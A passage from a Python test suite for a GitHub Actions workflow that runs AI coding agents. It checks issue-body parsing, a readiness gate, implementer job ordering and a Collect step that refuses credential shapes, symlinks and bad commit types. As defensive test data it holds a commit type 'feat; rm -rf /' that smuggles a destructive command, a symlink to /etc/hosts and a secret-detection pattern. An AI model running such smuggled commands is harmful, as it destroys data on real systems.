        status, output = self.run_contract("Fix it.\n\n## Reproduction\nRun x.\n\n" + t)
        self.assertEqual((status, output.strip()), (0, "reproduction=true"))

    def test_a_near_miss_reproduction_heading_is_refused_before_any_spend(self):
        for heading in self.NEAR_MISSES:
            with self.subTest(heading=heading):
                status, output = self.run_contract("Fix it.\n\n" + heading + "\nRun x.\n\n" + self.TESTS)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue has a reproduction heading that is not exactly "
                              "`## Reproduction`", output)
                self.assertNotIn("reproduction=", output)

    def test_the_epic_planner_reads_a_near_miss_as_the_contract_step_does(self):
        """An epic's lots are held to route's contract by agent-plan-epic, not
        by the contract step: the two readings must agree on every body."""
        from importlib.machinery import SourceFileLoader
        sys.dont_write_bytecode = True  # no __pycache__ left under .github/
        planner = SourceFileLoader("agent_plan_epic", str(ROOT / ".github/agent-plan-epic")).load_module()
        t = self.TESTS
        bodies = ["Fix it.\n\n## Reproduction\nRun x, see y.\n\n" + t,
                  "Fix it. Steps to reproduce are below.\nrepro: run x\n\n" + t,
                  "Fix it.\n\n## Reproduction\n```bash\n# reproduce with the July pack\nmake x\n```\n\n" + t,
                  "Fix it.\n\n## Reproduction\n~~~\n## Repro\n~~~\n\n" + t,
                  "Fix it.\n\n#45 reproduces on staging\n\n" + t,
                  "Build it.\n\n## Reprocessing the pack\nx\n\n" + t,
                  "Build it.\n\n## Reproducibility notes\nx\n\n" + t]
        bodies += ["Fix it.\n\n" + h + "\nRun x.\n\n" + t for h in self.NEAR_MISSES]
        for body in bodies:
            with self.subTest(body=body[:50]):
                status, output = self.run_contract(body)
                refused = status != 0 and "not exactly `## Reproduction`" in output
                self.assertEqual(planner.near_miss_reproduction(body), refused, output)

    def test_the_contract_step_and_the_epic_planner_end_a_section_at_the_same_line(self):
        """A single issue and a lot carrying the same text owe the same RED run
        and name the same cases: both readers end a section at the next ATX
        heading of level 1 or 2, and at nothing else."""
        from importlib.machinery import SourceFileLoader
        sys.dont_write_bytecode = True  # no __pycache__ left under .github/
        planner = SourceFileLoader("agent_plan_epic", str(ROOT / ".github/agent-plan-epic")).load_module()
        t = self.TESTS
        repro = "Fix it.\n\n## Reproduction\n"
        bodies = {
            "an H1 inside Reproduction": repro + "# on staging, run the July import\nsee the 500\n\n" + t,
            "a tab H1 inside Reproduction": repro + "#\ton staging\nsee the 500\n\n" + t,
            "an H1 inside Tests to land": repro + "run x\n\n## Tests to land\n# unit\n- A case\n",
            "an H3 inside Reproduction": repro + "### On staging\nrun x\n\n" + t,
            "an H3 inside Tests to land": repro + "run x\n\n## Tests to land\n### Unit\n- A case\n",
            "a #-word inside Reproduction": repro + "#45 fails the same way\n\n" + t,
            "CRLF": "Fix it.\r\n\r\n## Reproduction\r\nrun x\r\n\r\n## Tests to land\r\n- A case\r\n",
            "CRLF, an H1 inside": "Fix it.\r\n\r\n## Reproduction\r\n# staging\r\n\r\n## Tests to land\r\n- A\r\n",
            "trailing spaces": "Fix it.\n\n## Reproduction  \nrun x\n\n## Tests to land \t\n- A case\n",
            "an empty Reproduction": repro + "\n" + t,
            "an empty Tests to land": repro + "run x\n\n## Tests to land\n\n## Notes\n- A case\n",
            "no Reproduction": "Build it.\n\n" + t,
            "an NBSP-only Reproduction": repro + "\u00a0\n\n" + t,
            "an ideographic-space-only Reproduction": repro + "\u3000\n\n" + t,
            "an NBSP-only Tests to land": repro + "run x\n\n## Tests to land\n\u00a0\n",
            "two Reproduction headings, the first empty": repro + "\n## Reproduction\nrun x\n\n" + t,
            "two Reproduction headings, both with content": repro + "run x\n\n" + t + "\n## Reproduction\nrun y\n",
        }
        for label, body in bodies.items():
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                tests = "no `## Tests to land` section" not in output
                self.assertEqual(planner.has_content(planner.section(body, "Tests to land", 2)), tests, output)
                if not tests:
                    continue
                duplicate = "more than one `## Reproduction` section" in output
                self.assertEqual(planner.duplicate_reproduction(body), duplicate, output)
                if duplicate:
                    continue
                empty = "section has no content" in output
                self.assertEqual(planner.empty_reproduction(body), empty, output)
                if empty:
                    continue
                self.assertEqual(status, 0, output)
                self.assertEqual(output.strip(), "reproduction=%s" % str(
                    planner.has_content(planner.section(body, "Reproduction", 2))).lower())

    def test_agent_go_alone_launches_a_run(self):
        """No label but `agent:go` is read: the contract step has no label input."""
        self.assertNotIn("ISSUE_LABELS", step(BASE, "route", "contract").get("env") or {})
        status, output = self.run_contract("Build it.\n\n## Tests to land\n- A case\n")
        self.assertEqual((status, output.strip()), (0, "reproduction=false"))

    def test_crlf_tests_to_land_section_with_no_content_is_rejected(self):
        """A web-UI-authored issue body arrives CRLF. awk splits records on \\n
        only, so a lone \\r was NF==1 — non-blank — and an empty section
        between two CRLF headings counted as a named case."""
        for ending in ("\n", "\r\n"):
            with self.subTest(line_ending=repr(ending)):
                body = ending.join(["Implement it.", "", "## Tests to land", "", "## Next steps", "- x"]) + ending
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0)
                self.assertIn("no `## Tests to land` section naming the cases", output)


class GateReady(Checker):
    """The one pre-spend readiness check, run for real in a scratch tree with a
    fake `make` — the script, not a copy of its logic."""

    FAKE_MAKE = '''make() {
      printf '%s\\n' "$*" >> "$MAKE_CALLS"
      [ "$MAKE_STATUS" -eq 0 ] || echo 'gate not ready — still placeholders: coverage'
      return "$MAKE_STATUS"
    }
    export -f make
    '''
    READY = {"RUNTIME": "claude", "EPIC": "false", "REPRODUCTION": "false", "RED_LOTS": "",
             "AGENT_TOOLCHAIN_AGENT": "configured", "AGENT_TOOLCHAIN_OPENCODE": "configured",
             "AGENT_TOOLCHAIN_EPIC": "configured", "AGENT_CAN_RUN_TESTS_AGENT": "true",
             "AGENT_CAN_RUN_TESTS_OPENCODE": "true", "AGENT_CAN_RUN_TESTS_EPIC": "true"}

    def gate(self, make_status=0, allowed="src/\n", **overrides):
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            (t / ".github").mkdir()
            if allowed is not None:
                (t / ".github/agent-allowed-paths").write_text(allowed)
            output, calls = t / "output", t / "calls"
            env = {"PATH": os.defpath, "GITHUB_OUTPUT": str(output), "MAKE_STATUS": str(make_status),
                   "MAKE_CALLS": str(calls), **self.READY, **overrides}
            gate_run = step(BASE, "route", "gate")["run"].strip()
            self.assertEqual(gate_run, "bash .github/agent-gate-ready")
            result = run_bash("bash %s" % GATE_READY, tmp, env, prefix=self.FAKE_MAKE)
            return (result, output.read_text() if output.exists() else "",
                    calls.read_text().strip() if calls.exists() else "")

    def assert_refused(self, got, words):
        result, output, _ = got
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertTrue(output.startswith("problem="), output)
        self.assertIn(words, output)
        self.assertIn("refused:", result.stderr)

    def test_a_ready_lane_passes_for_every_implementer(self):
        for overrides in ({}, {"RUNTIME": "openrouter"}, {"EPIC": "true", "RED_LOTS": "12"},
                          {"REPRODUCTION": "true"}):
            with self.subTest(**overrides):
                result, output, calls = self.gate(**overrides)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(output, "")
                self.assertEqual(calls, "-s gate-ready")

    def test_an_unfilled_gate_is_refused(self):
        for status in (2, 127):
            with self.subTest(make_status=status):
                self.assert_refused(self.gate(make_status=status), "the project gate is not filled in")

    def test_an_empty_or_missing_allowlist_is_refused(self):
        for allowed in ("", "# nothing granted yet\n\n   \n", None):
            with self.subTest(allowed=allowed):
                self.assert_refused(self.gate(allowed=allowed), "agent-allowed-paths")

    def test_the_selected_implementers_placeholder_toolchain_is_refused(self):
        cases = (({"AGENT_TOOLCHAIN_AGENT": "placeholder"}, "`agent` job's toolchain"),
                 ({"RUNTIME": "openrouter", "AGENT_TOOLCHAIN_OPENCODE": "placeholder"},
                  "`agent-opencode` job's toolchain"),
                 ({"EPIC": "true", "AGENT_TOOLCHAIN_EPIC": "placeholder"}, "`agent-epic` job's toolchain"),
                 ({"AGENT_TOOLCHAIN_AGENT": ""}, "`agent` job's toolchain"),
                 ({"AGENT_TOOLCHAIN_AGENT": "Configured"}, "`agent` job's toolchain"),
                 ({"RUNTIME": ""}, "no implementer runtime was chosen"))
        for overrides, words in cases:
            with self.subTest(**overrides):
                self.assert_refused(self.gate(**overrides), words)

    def test_only_the_selected_implementers_toolchain_matters(self):
        result, _, _ = self.gate(AGENT_TOOLCHAIN_OPENCODE="placeholder", AGENT_TOOLCHAIN_EPIC="placeholder")
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_a_red_run_owed_without_a_test_command_is_refused(self):
        cases = (({"REPRODUCTION": "true", "AGENT_CAN_RUN_TESTS_AGENT": "false"}, "`agent` job grants"),
                 ({"RUNTIME": "openrouter", "REPRODUCTION": "true", "AGENT_CAN_RUN_TESTS_OPENCODE": "false"},
                  "`agent-opencode` job grants"),
                 ({"EPIC": "true", "RED_LOTS": "12 14", "AGENT_CAN_RUN_TESTS_EPIC": "false"},
                  "`agent-epic` job grants"))
        for overrides, words in cases:
            with self.subTest(**overrides):
                self.assert_refused(self.gate(**overrides), words)

    def test_no_red_run_owed_needs_no_test_command(self):
        for overrides in ({"AGENT_CAN_RUN_TESTS_AGENT": "false"},
                          {"EPIC": "true", "RED_LOTS": " ", "AGENT_CAN_RUN_TESTS_EPIC": "false"},
                          {"EPIC": "true", "REPRODUCTION": "true", "RED_LOTS": "",
                           "AGENT_CAN_RUN_TESTS_EPIC": "false"}):
            with self.subTest(**overrides):
                result, _, _ = self.gate(**overrides)
                self.assertEqual(result.returncode, 0, result.stderr)

    def test_the_shipped_mirrors_refuse_every_implementer(self):
        """This skeleton cannot run its own lane: its toolchains are placeholders."""
        env = BASE["jobs"]["route"]["env"]
        shipped = {k: v for k, v in env.items() if k.startswith("AGENT_TOOLCHAIN_")}
        for overrides in ({}, {"RUNTIME": "openrouter"}, {"EPIC": "true"}):
            with self.subTest(**overrides):
                self.assert_refused(self.gate(**{**shipped, **overrides}), "toolchain is not set up")

    def test_decorative_or_skippable_readiness_is_rejected(self):
        def run(text):
            def mutate(wf):
                step(wf, "route", "gate")["run"] = text
            mutate.__name__ = text
            return mutate

        def skippable(wf):
            step(wf, "route", "gate")["continue-on-error"] = True

        def conditional(wf):
            step(wf, "route", "gate")["if"] = "false"

        def misfed(wf):
            step(wf, "route", "gate")["env"]["REPRODUCTION"] = "false"

        def no_epic(wf):
            del step(wf, "route", "gate")["env"]["EPIC"]

        self.cases(((run("echo make -s gate-ready\n"), "calls the tested script"),
                    (run("bash -n .github/agent-gate-ready\n"), "calls the tested script"),
                    (skippable, "cannot be ignored"), (conditional, "whenever the lane is configured"),
                    (misfed, "handed the runtime, the epic flag"), (no_epic, "handed the runtime, the epic flag")))


class Mirrors(Checker):
    """AGENT_TOOLCHAIN and AGENT_CAN_RUN_TESTS live on each implementer and are
    mirrored on route, which refuses on the mirror; they must agree."""

    def test_a_mirror_disagreeing_with_its_job_is_rejected(self):
        for job, key, mirror, value in (("agent", "AGENT_TOOLCHAIN", "AGENT_TOOLCHAIN_AGENT", "configured"),
                                        ("agent-opencode", "AGENT_TOOLCHAIN", "AGENT_TOOLCHAIN_OPENCODE",
                                         "configured"),
                                        ("agent-epic", "AGENT_TOOLCHAIN", "AGENT_TOOLCHAIN_EPIC", "configured")):
            with self.subTest(job=job, side="job"):
                self.assert_fails_with(mutated(lambda wf: wf["jobs"][job]["env"].__setitem__(key, value)),
                                       "route's %s mirrors job `%s`" % (mirror, job))
            with self.subTest(job=job, side="route"):
                self.assert_fails_with(mutated(lambda wf: wf["jobs"]["route"]["env"].__setitem__(mirror, value)),
                                       "route's %s mirrors job `%s`" % (mirror, job))

    def test_both_sides_configured_together_remain_allowed(self):
        def mutate(wf):
            for job, suffix in (("agent", "AGENT"), ("agent-opencode", "OPENCODE"), ("agent-epic", "EPIC")):
                wf["jobs"][job]["env"]["AGENT_TOOLCHAIN"] = "configured"
                wf["jobs"]["route"]["env"]["AGENT_TOOLCHAIN_" + suffix] = "configured"
        self.assert_allowed(mutated(mutate))

    def test_a_toolchain_value_outside_the_two_is_rejected(self):
        def mutate(wf):
            wf["jobs"]["agent"]["env"]["AGENT_TOOLCHAIN"] = "yes"
            wf["jobs"]["route"]["env"]["AGENT_TOOLCHAIN_AGENT"] = "yes"
        self.assert_fails_with(mutated(mutate), "as `placeholder` or `configured`")

    def test_a_mirror_dropped_or_a_copy_set_elsewhere_is_rejected(self):
        def dropped(wf):
            del wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"]

        def in_a_step(wf):
            step(wf, "agent", "snapshot")["env"]["AGENT_CAN_RUN_TESTS"] = "true"

        def in_the_review(wf):
            wf["jobs"]["review"]["env"]["AGENT_TOOLCHAIN"] = "configured"

        def in_the_workflow(wf):
            wf["env"] = {"AGENT_TOOLCHAIN": "configured"}

        def extra_route_env(wf):
            wf["jobs"]["route"]["env"]["EXTRA"] = "x"

        self.cases(((dropped, "route's AGENT_CAN_RUN_TESTS_EPIC mirrors"),
                    (in_a_step, "set on the implementer jobs and route's mirrors only"),
                    (in_the_review, "set on the implementer jobs and route's mirrors only"),
                    (in_the_workflow, "set on the implementer jobs and route's mirrors only"),
                    (extra_route_env, "route's env is its model and the six mirrors")))


class Implementers(Checker):
    """Exactly one implementer runs, and each runs its steps in order."""

    def test_more_than_one_implementer_able_to_run_is_rejected(self):
        for job, cond in (("agent", "needs.route.outputs.ready == 'true'"),
                          ("agent-opencode", "needs.route.outputs.ready == 'true'"),
                          ("agent-opencode", "needs.route.outputs.ready == 'true' && "
                                             "needs.route.outputs.runtime == 'claude'"),
                          ("agent", "always() && needs.route.outputs.runtime == 'claude'"),
                          ("agent", BASE["jobs"]["agent"]["if"].replace(
                              " && needs.route.outputs.epic != 'true'", "")),
                          ("agent-epic", BASE["jobs"]["agent-epic"]["if"].replace(
                              " && needs.route.outputs.epic == 'true'", ""))):
            with self.subTest(job=job, cond=cond):
                self.assert_fails_with(mutated(lambda wf: wf["jobs"][job].__setitem__("if", cond)),
                                       "exactly one implementer runs")

    def test_implementer_not_waiting_on_route_is_rejected(self):
        for job in ("agent", "agent-opencode", "agent-epic"):
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda wf: wf["jobs"][job].pop("needs")),
                                       "needs `route` and nothing else")

    def test_steps_moved_or_weakened_are_rejected(self):
        def snapshot_first(wf):
            st = job_steps(wf, "agent")
            st.insert(0, st.pop(next(i for i, s in enumerate(st) if s.get("id") == "snapshot")))

        def snapshot_after_model(wf):
            st = job_steps(wf, "agent")
            snap = st.pop(next(i for i, s in enumerate(st) if s.get("id") == "snapshot"))
            st.insert(next(i for i, s in enumerate(st) if s.get("id") == "model") + 1, snap)

        def model_on_always(wf):
            claude_step(wf, "agent")["if"] = "always()"

        def second_model(wf):
            job_steps(wf, "agent").append(copy.deepcopy(claude_step(wf, "agent")))

        def upload_moved(wf):
            st = job_steps(wf, "agent-opencode")
            up = st.pop(next(i for i, s in enumerate(st) if (s.get("with") or {}).get("name") == "agent-patch"))
            st.append(up)

        def upload_short(wf):
            next(s for s in job_steps(wf, "agent-epic")
                 if (s.get("with") or {}).get("name") == "agent-patch")["with"]["retention-days"] = 7

        def checkout_persists(wf):
            del job_steps(wf, "agent")[0]["with"]["persist-credentials"]

        def body_from_api(wf):
            step(wf, "agent-opencode", "snapshot")["env"]["ISSUE_BODY"] = "${{ steps.x.outputs.body }}"

        def no_collect_output(wf):
            del wf["jobs"]["agent"]["outputs"]["collect_problem"]

        self.cases(((snapshot_first, "after checkout and before the model"),
                    (snapshot_after_model, "after checkout and before the model"),
                    (model_on_always, "keeps the implicit success() guard"),
                    (second_model, "runs its model in exactly one step"),
                    (upload_moved, "straight after Collect"),
                    (upload_short, "straight after Collect, for 90 days"),
                    (checkout_persists, "persisting no credential"),
                    (body_from_api, "writes the event's issue body"),
                    (no_collect_output, "exposes Collect's refusal as `collect_problem`")))

    def test_prompt_mutants_are_rejected(self):
        def cut(job, text, new):
            def mutate(wf):
                st = claude_step(wf, job)
                self.assertIn(text, st["with"]["prompt"])
                st["with"]["prompt"] = st["with"]["prompt"].replace(text, new)
            mutate.__name__ = "%s: %s" % (job, new)
            return mutate

        self.cases(((cut("agent", "reproduce the bug as a failing test first", "do as you see fit"),
                     "asks for a RED run"),
                    (cut("agent", "alone on one line", "anywhere"), "asks for the commit type"),
                    (cut("agent", "Implement the issue", "Implement ${{ github.event.issue.title }}"),
                     "interpolates the issue number and nothing else"),
                    (cut("agent-epic", "reproduces the bug as a failing test first", "does whatever"),
                     "asks for a RED run"),
                    (cut("agent-epic", "Build the epic", "Build ${{ github.event.issue.body }}"),
                     "interpolates the issue number and nothing else")))

    def test_prompt_drift_between_the_implementers_is_rejected(self):
        def mutate(wf):
            env = step(wf, "agent-opencode", "prompt")["env"]
            env["PROMPT"] = env["PROMPT"].replace("Do not run git", "Run git freely")
        self.assert_fails_with(mutated(mutate), "the Claude step's prompt, word for word")


class GitFixtures:
    """Scratch repositories for the steps that run git, and the commit type's
    fixed refusal. A mixin, not a TestCase, so no test runs twice."""

    TYPES = ("feat", "fix", "refactor", "docs", "test", "chore", "perf", "ci")
    TYPE_PROBLEM = ("the commit type the implementer wrote is not exactly one of "
                    "feat, fix, refactor, docs, test, chore, perf, ci")
    TYPE_REFUSAL = "refused: " + TYPE_PROBLEM + "; nothing is published\n"

    def git_fixture(self, tmp):
        env = {"PATH": tool_path("git", "jq"), "HOME": tmp, "GIT_CONFIG_NOSYSTEM": "1",
               "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
               "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
        for cmd in (["git", "init", "-q"], ["git", "commit", "-q", "--allow-empty", "-m", "base"]):
            subprocess.run(cmd, cwd=tmp, env=env, check=True, capture_output=True)
        # Outside the checkout: Collect stages the whole tree.
        fd, output = tempfile.mkstemp()
        os.close(fd)
        self.addCleanup(os.unlink, output)
        env["GITHUB_OUTPUT"] = output
        return env


class Collect(GitFixtures, Checker):
    """Collect, run for real on a scratch repository: the RED run, the commit
    type, the credential tripwire, and the refusals naming themselves."""

    def run_collect(self, job, tmp, files=None, agent=None, reproduction="false"):
        env = self.git_fixture(tmp)
        env["REPRODUCTION"] = reproduction
        env["MODEL_OUTCOME"] = "success"
        t = Path(tmp)
        (t / ".agent").mkdir()
        for name, text in {"pr-body.md": "body\n", **(agent or {})}.items():
            if text is not None:
                (t / ".agent" / name).write_text(text)
        for name, text in ({"src.txt": "x = 1\n"} if files is None else files).items():
            (t / name).write_bytes(text if isinstance(text, bytes) else text.encode())
        result = run_bash(collect(BASE, job)["run"], tmp, env)
        return result, Path(env["GITHUB_OUTPUT"]).read_text()

    def test_collect_owes_a_red_run_only_when_the_issue_has_a_reproduction(self):
        for job in ("agent", "agent-opencode"):
            for reproduction, red, ok in (("true", False, False), ("true", True, True), ("false", False, True)):
                with self.subTest(job=job, reproduction=reproduction, red=red), \
                        tempfile.TemporaryDirectory() as tmp:
                    result, _ = self.run_collect(job, tmp, reproduction=reproduction,
                                                 agent={"red-run.txt": "$ make test\nexit 1\n" if red else None})
                    self.assertEqual(result.returncode == 0, ok, result.stderr)
                    if not ok:
                        self.assertIn("owes a RED run", result.stderr)

    def test_collect_refuses_a_commit_type_off_the_list_before_the_upload(self):
        for job in ("agent", "agent-opencode"):
            for content, ok in (("chore x\n", False), ("perf\n", True), (None, True), ("FEAT\n", False)):
                with self.subTest(job=job, content=content), tempfile.TemporaryDirectory() as tmp:
                    result, output = self.run_collect(job, tmp, agent={"commit-type": content})
                    self.assertEqual(result.returncode == 0, ok, result.stderr)
                    if not ok:
                        self.assertEqual(result.stderr, self.TYPE_REFUSAL)
                        self.assertEqual(output, "problem=" + self.TYPE_PROBLEM + "\n")
                        self.assertFalse((Path(tmp) / ".agent/agent.patch").exists())

    def test_collect_refusals_name_themselves(self):
        for job in ("agent", "agent-opencode"):
            for case, expected in (("no-body", "the agent wrote no non-empty .agent/pr-body.md"),
                                   ("no-red", "the issue has a ## Reproduction section, so it owes a RED run"),
                                   ("no-change", "the agent produced no change"),
                                   ("link", ".agent/ holds a symbolic link"),
                                   ("shape", "a file under .agent/ holds a credential shape")):
                with self.subTest(job=job, case=case), tempfile.TemporaryDirectory() as tmp:
                    agent = {"pr-body.md": None if case == "no-body" else "body\n",
                             "red-run.txt": None if case == "no-red" else "$ make test\nexit 1\n",
                             "scratch.txt": KEY if case == "shape" else None}
                    if case == "link":
                        Path(tmp, ".agent").mkdir()
                        Path(tmp, ".agent/l").symlink_to("/etc/hosts")
                    files = {} if case == "no-change" else None
                    result, output = self.run_collect_keep(job, tmp, files, agent,
                                                           "true" if case == "no-red" else "false")
                    self.assertNotEqual(result.returncode, 0)
                    self.assertTrue(output.startswith("problem=" + expected), output)
                    self.assertNotIn(KEY, output + result.stderr)

    def run_collect_keep(self, job, tmp, files, agent, reproduction):
        """run_collect, tolerating an .agent/ a case already made (the link)."""
        env = self.git_fixture(tmp)
        env["REPRODUCTION"] = reproduction
        env["MODEL_OUTCOME"] = "success"
        t = Path(tmp)
        (t / ".agent").mkdir(exist_ok=True)
        for name, text in agent.items():
            if text is not None:
                (t / ".agent" / name).write_text(text)
        for name, text in ({"src.txt": "x = 1\n"} if files is None else files).items():
            (t / name).write_text(text)
        result = run_bash(collect(BASE, job)["run"], tmp, env)
        return result, Path(env["GITHUB_OUTPUT"]).read_text()

    def test_collect_refuses_a_key_shape_and_never_prints_it(self):
        for job in ("agent", "agent-opencode"):
            for where in (None, "prose", "issue", "body", "patch", "red", "scratch", "binary",
                          "alphabet", "link-file", "link-dir"):
                with self.subTest(job=job, where=where), tempfile.TemporaryDirectory() as tmp:
                    t = Path(tmp)
                    (t / ".agent").mkdir()
                    if str(where).startswith("link"):
                        # Outside the repository, so neither the diff nor a
                        # non-following grep sees the target.
                        outside = Path(tempfile.mkdtemp())
                        self.addCleanup(shutil.rmtree, outside)
                        (outside / "k.txt").write_text(KEY)
                        (t / ".agent/extra").symlink_to(outside / "k.txt" if where == "link-file" else outside)
                    agent = {"pr-body.md": "body\n" + (KEY if where == "body" else "")
                             + (PROSE if where == "prose" else "")
                             + (ALPHABET_KEY if where == "alphabet" else ""),
                             # A human may quote a key shape in the issue:
                             # Collect removes the body before it scans.
                             "issue-body.md": "issue\n" + (KEY if where == "issue" else ""),
                             "red-run.txt": KEY if where == "red" else None,
                             "scratch.txt": KEY if where == "scratch" else None}
                    files = {"src.txt": "x = 1\n" + (KEY if where == "patch" else "")}
                    if where == "binary":
                        files["blob.bin"] = b"\0\1\2" + KEY.encode() + b"\0"
                    env = self.git_fixture(tmp)
                    env["REPRODUCTION"] = "false"
                    env["MODEL_OUTCOME"] = "success"
                    for name, text in agent.items():
                        if text is not None:
                            (t / ".agent" / name).write_text(text)
                    for name, text in files.items():
                        (t / name).write_bytes(text if isinstance(text, bytes) else text.encode())
                    result = run_bash(collect(BASE, job)["run"], tmp, env)
                    if where in (None, "prose", "issue"):
                        self.assertEqual(result.returncode, 0, result.stderr)
                        self.assertFalse((t / ".agent/issue-body.md").exists())
                    else:
                        self.assertNotEqual(result.returncode, 0)
                        self.assertIn("symbolic link" if str(where).startswith("link") else "credential shape",
                                      result.stderr)
                    self.assertNotIn(KEY, result.stdout + result.stderr)
                    self.assertNotIn(ALPHABET_KEY, result.stdout + result.stderr)

    def test_naming_the_credential_remains_allowed(self):
        with tempfile.TemporaryDirectory() as tmp:
            result, _ = self.run_collect("agent", tmp, agent={
                "pr-body.md": "Rotate `ANTHROPIC_API_KEY`; keys start with sk-ant- and are secret.\n"})
            self.assertEqual(result.returncode, 0, result.stderr)

    def test_collect_mutants_are_rejected(self):
        def drift(wf):
            collect(wf, "agent-opencode")["run"] += "true\n"

        def red_keyed_elsewhere(wf):
            collect(wf, "agent")["env"] = {"REPRODUCTION": "${{ steps.model.outputs.reproduction }}"}

        def no_problem(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace('echo "problem=the agent produced no change" >> "$GITHUB_OUTPUT"\n', "")

        def echoed_problem(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace('echo "problem=the agent produced no change"',
                                          'echo "problem=$(cat .agent/pr-body.md)"')

        def no_type_check(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace("type=feat\n", "")

        def narrow_alphabet(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace("[A-Za-z0-9._~+/=-]{8,}", "[A-Za-z0-9_-]{8,}")

        def body_only(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace('for pair in ".agent:a file under .agent/"',
                                          'for pair in ".agent/pr-body.md:the body"')

        def no_link_check(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace("links=$(find .agent -type l)", "links=")

        def outcome_from_the_model(wf):
            collect(wf, "agent")["env"]["MODEL_OUTCOME"] = "${{ steps.model.outputs.outcome }}"

        def outcome_from_the_conclusion(wf):
            collect(wf, "agent")["env"]["MODEL_OUTCOME"] = "${{ steps.model.conclusion }}"

        def body_relaxed_always(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace('if [ "$MODEL_OUTCOME" = "success" ] && [ ! -s .agent/pr-body.md ]; then',
                                          "if [ ! -s .agent/pr-body.md ] && false; then")

        def type_relaxed(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace('if [ -e .agent/commit-type ]; then',
                                          'if [ "$MODEL_OUTCOME" = "success" ] && [ -e .agent/commit-type ]; then')

        def stand_in_written(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace(
                'if [ "$MODEL_OUTCOME" = "success" ] && [ ! -s .agent/pr-body.md ]; then',
                "printf 'stopped\\n' > .agent/pr-body.md\n"
                'if [ "$MODEL_OUTCOME" = "success" ] && [ ! -s .agent/pr-body.md ]; then')

        def cancelled_let_through(wf):
            st = collect(wf, "agent")
            st["run"] = st["run"].replace(
                'if [ "$MODEL_OUTCOME" != "success" ] && [ "$MODEL_OUTCOME" != "failure" ]; then',
                'if [ "$MODEL_OUTCOME" = "skipped" ]; then')

        def collect_unguarded(wf):
            collect(wf, "agent")["if"] = "${{ always() }}"

        self.cases(((drift, "Collect is byte-identical"),
                    (red_keyed_elsewhere, "owes a RED run exactly when"),
                    (outcome_from_the_model, "owes a RED run exactly when"),
                    (outcome_from_the_conclusion, "owes a RED run exactly when"),
                    (body_relaxed_always, "relaxes only the body and the RED run"),
                    (type_relaxed, "relaxes only the body and the RED run"),
                    (stand_in_written, "relaxes only the body and the RED run"),
                    (cancelled_let_through, "relaxes only the body and the RED run"),
                    (collect_unguarded, "follow the model on the implicit success()"),
                    (no_problem, "names every refusal on its `problem` output"),
                    (echoed_problem, "as a fixed text"),
                    (no_type_check, "refuses a commit type off the allowlist"),
                    (narrow_alphabet, "refuses a key shape anywhere"),
                    (body_only, "refuses a key shape anywhere"),
                    (no_link_check, "refuses a symbolic link")))


class Salvage(GitFixtures, Checker):
    """A model step that did not finish is salvaged as a draft: Collect, run
    for real, relaxes the body and the owed RED run and nothing else, and
    refuses an outcome that is neither finished nor failed
    (docs/agent-loop.md § Salvaging an unfinished run)."""

    JOBS = ("agent", "agent-opencode", "agent-epic")

    def tree(self, tmp, job, outcome="failure", body=False, change=True, extra=None):
        env = self.git_fixture(tmp)
        env["MODEL_OUTCOME"] = outcome
        t = Path(tmp)
        (t / ".agent").mkdir()
        if job == "agent-epic":
            env.update(BASE=subprocess.run(["git", "rev-parse", "HEAD"], cwd=tmp, env=env, check=True,
                                           capture_output=True, text=True).stdout.strip(), RED_LOTS="12")
        else:
            env["REPRODUCTION"] = "true"
        if body:
            (t / ".agent/pr-body.md").write_text("the model's own body\n")
        if change:
            (t / "src.txt").write_text("half a feature\n")
        if extra:
            extra(t)
        return env, t

    def run_tree(self, job, tmp, **kwargs):
        env, t = self.tree(tmp, job, **kwargs)
        result = run_bash(collect(BASE, job)["run"], tmp, env)
        return result, Path(env["GITHUB_OUTPUT"]).read_text(), t

    def test_collect_salvages_an_unfinished_run(self):
        """No body and no RED run, after a model step that failed: the change
        is uploaded, and no body is made up here — `body` stands in for it."""
        for job in self.JOBS:
            with self.subTest(job=job), tempfile.TemporaryDirectory() as tmp:
                result, _, t = self.run_tree(job, tmp)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn("half a feature", (t / ".agent/agent.patch").read_text())
                self.assertFalse((t / ".agent/pr-body.md").exists())
            with self.subTest(job=job, body="kept"), tempfile.TemporaryDirectory() as tmp:
                result, _, t = self.run_tree(job, tmp, body=True)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual((t / ".agent/pr-body.md").read_text(), "the model's own body\n")

    def test_collect_holds_an_unfinished_run_to_every_integrity_refusal(self):
        """Salvage is no way round Collect: no change, a link, a key shape and
        a commit type off the list each refuse, and upload nothing, exactly
        as after a model step that finished."""
        def link(t):
            (t / ".agent/l").symlink_to("/etc/hosts")

        def shape(t):
            (t / ".agent/scratch.txt").write_text(KEY)

        def shape_in_patch(t):
            (t / "leak.txt").write_text("token = " + KEY + "\n")

        def bad_type(t):
            (t / ".agent/commit-type").write_text("feat; rm -rf /\n")

        cases = (("no-change", dict(change=False), "the agent produced no change"),
                 ("link", dict(extra=link), ".agent/ holds a symbolic link"),
                 ("shape", dict(extra=shape), "a file under .agent/ holds a credential shape"),
                 # The patch is written under .agent/ before the scan, so a key
                 # in the change is found there first.
                 ("shape-in-patch", dict(extra=shape_in_patch), "a file under .agent/ holds a credential shape"),
                 ("type", dict(extra=bad_type), self.TYPE_PROBLEM))
        for job in self.JOBS:
            for case, kwargs, expected in cases:
                with self.subTest(job=job, case=case), tempfile.TemporaryDirectory() as tmp:
